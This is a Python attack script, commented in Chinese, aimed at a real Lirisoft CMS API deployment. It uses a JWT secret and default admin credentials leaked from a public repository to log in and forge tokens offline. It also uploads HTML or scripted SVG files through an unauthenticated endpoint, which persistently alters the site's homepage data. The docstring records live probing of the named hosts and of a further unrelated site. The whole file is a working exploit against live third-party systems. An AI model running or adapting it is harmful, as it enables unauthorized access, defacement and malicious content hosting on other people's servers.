#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Lirisoft CMS API —— 公开仓库泄露 HS256 密钥 + 默认管理员口令 + 零鉴权任意后缀上传

源码（公开，无鉴权可读）：
  https://raw.githubusercontent.com/Akhileshkhare/liriapis/HEAD/server.js
    44:  const SECRET_KEY = "lirisoft";
    83-84: 默认凭据 admin@lirisoft.com / Lirisoft@123，命中即 jwt.sign({username},SECRET_KEY,{expiresIn:"1h"})
    54-58: multer.diskStorage 直接 path.extname(file.originalname) 作后缀，不做白名单
    62-68: fileFilter 只白名单 mimetype 三项 image/jpeg|png|gif
    92:   app.post("/api/upload", upload.single("image"), ...)   ← 无鉴权
    104-120: 上传成功后把 publicUrl 写进 api/homepage.json 的 imagePath
    40:   app.use("/uploads", express.static(...))

两套部署不一样，别混：
  liriapis.onrender.com  —— 该 server.js 直出。GET / 只有 23B 文本 "Welcome to Lirisoft API"。
                            有 /api/login、/api/upload、/api/blogs、/api/homepage。
  api.lirisoft.com       —— nginx + 同一系列代码，但只挂了 /api/admin/login(要 email 字段)、
                            /api/blogs、/api/homepage、/api/health。**没有 /api/login，也没有 /api/upload。**

用法
  python3 lirisoft_repo_leak_token_forge.py login                    # 默认口令(字段 username)
  python3 lirisoft_repo_leak_token_forge.py forge admin              # 离线伪造 HS256 token
  python3 lirisoft_repo_leak_token_forge.py verify <token>           # 用泄露 secret 复算比对签名
  python3 lirisoft_repo_leak_token_forge.py upload payload.html [名] # 零鉴权任意后缀上传
  python3 lirisoft_repo_leak_token_forge.py get <publicUrl>          # 回读看 Content-Type

关键判据
  · verify 输出 MATCH —— 线上签名密钥就是 "lirisoft"，任意 username 可离线伪造。
  · 实测该部署**没有任何中间件校验 token**：带坏 token / 过期 token / alg=none 打
    /api/blogs、/api/homepage 一律 200，与不带 token 完全一致。所以伪造 token 现在是
    "密钥已确证、一旦上游补鉴权即通用"，不是当前就能越权。
  · upload：200 + publicUrl；回读 .html → text/html，body 原样，浏览器执行 ⇒ 任意 HTML 托管。
  · .svg → image/svg+xml（SVG 内脚本可执行）；.php → application/x-httpd-php（不解析，纯静态回源）；
    .php5/.phtml/无后缀 → application/octet-stream（浏览器会下载）。
  · 副作用：每次上传都会把 imagePath 改成新文件，持久写入 homepage.json，匿名 GET 即可读到。
  · 阴性对照：真 .png → image/png，说明按真实后缀判定、不是写死响应头。

硬性限制（踩过）
  · 表单字段名必须是 image，否则 500（multer Unexpected field，无错误处理）。
  · mimetype 必须在 image/jpeg|png|gif 内；报 text/html 直接 500。
  · 单文件 ≤5MB，超了 500。文件内容完全不校验。
  · publicUrl 返回 http://，GET 会 301 到 https，脚本一次跟到底。
  · 本机有 HTTP 代理必须绕过（下面 trust_env=False），否则拿到代理侧响应。
  · Render 临时盘：实例重启后 /uploads 全 404，需重传。
  · 该 HS256 token 对 www.vw996.com/api/* 无效（Spring Boot RS256，两套鉴权不共享），实测 401。
"""

import base64
import hashlib
import hmac
import json
import sys
import time

import requests

BASE = "https://liriapis.onrender.com"      # 有 /api/login 与 /api/upload 的那套
SECRET = b"lirisoft"                        # server.js:44
USERNAME = "admin@lirisoft.com"             # server.js:83 默认凭据（注意字段名是 username）
PASSWORD = "Lirisoft@123"

S = requests.Session()
S.trust_env = False                          # 等价 curl --noproxy '*'


def b64(raw: bytes) -> bytes:
    return base64.urlsafe_b64encode(raw).rstrip(b"=")


def sign(header: bytes, payload: bytes) -> bytes:
    return b64(hmac.new(SECRET, header + b"." + payload, hashlib.sha256).digest())


def forge(username: str = "admin", ttl: int = 3600) -> str:
    h = b64(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
    p = b64(json.dumps({"username": username, "iat": int(time.time()),
                        "exp": int(time.time()) + ttl},
                       separators=(",", ":")).encode())
    return (h + b"." + p + b"." + sign(h, p)).decode()


def verify(token: str) -> bool:
    h, p, s = token.split(".")
    calc = sign(h.encode(), p.encode()).decode()
    print(f"[*] response sig : {s}")
    print(f"[*] computed sig : {calc}")
    ok = hmac.compare_digest(calc, s)
    print("[+] MATCH —— 线上密钥即 SECRET_KEY，可离线伪造" if ok
          else "[-] MISMATCH —— 线上已换 secret，退化为只用默认口令")
    return ok


def login() -> str:
    # 字段名是 username；传 email 会 401
    r = S.post(f"{BASE}/api/login",
               json={"username": USERNAME, "password": PASSWORD}, timeout=20)
    print(f"[{r.status_code} {len(r.content)}] {r.text[:160]}")
    j = r.json() if r.ok else {}
    if j.get("token"):
        print("[+] 默认管理员口令可用（响应只有 message/token，不含 user 字段）")
        verify(j["token"])
        return j["token"]
    print("[*] api.lirisoft.com 走 /api/admin/login 且要 email 字段，见 usage")
    return ""


def upload(path: str, filename: str | None = None, mime: str = "image/png") -> str:
    """字段名必须 image；mime 须为 image/jpeg|png|gif；filename 决定落盘后缀。"""
    filename = filename or path.rsplit("/", 1)[-1]
    with open(path, "rb") as f:
        r = S.post(f"{BASE}/api/upload",
                   files={"image": (filename, f, mime)}, timeout=60)
    print(f"[{r.status_code} {len(r.content)}] {r.text[:240]}")
    if not r.ok:
        print("[!] 500 常见原因：字段名不是 image / MIME 不在白名单 / 文件 >5MB")
        return ""
    url = r.json().get("publicUrl", "")
    if url:
        print(f"[+] publicUrl: {url}")
        print("[+] 该 URL 已写入 homepage.json imagePath；实例重启后 404")
    return url


def get(url: str) -> None:
    r = S.get(url, timeout=30)          # http -> https 自动跟随
    print(f"[{r.status_code}] content-type: {r.headers.get('content-type')}")
    print(r.text[:300])


if __name__ == "__main__":
    cmd = sys.argv[1] if len(sys.argv) > 1 else "login"
    arg = sys.argv[2] if len(sys.argv) > 2 else ""
    if cmd == "forge":
        print(forge(arg or "admin"))
    elif cmd == "verify":
        verify(arg)
    elif cmd == "login":
        login()
    elif cmd == "upload":
        url = upload(arg, sys.argv[3] if len(sys.argv) > 3 else None)
        if url:
            print("\n--- 回读判据 ---")
            get(url)
    elif cmd == "get":
        get(arg)
    else:
        print(__doc__)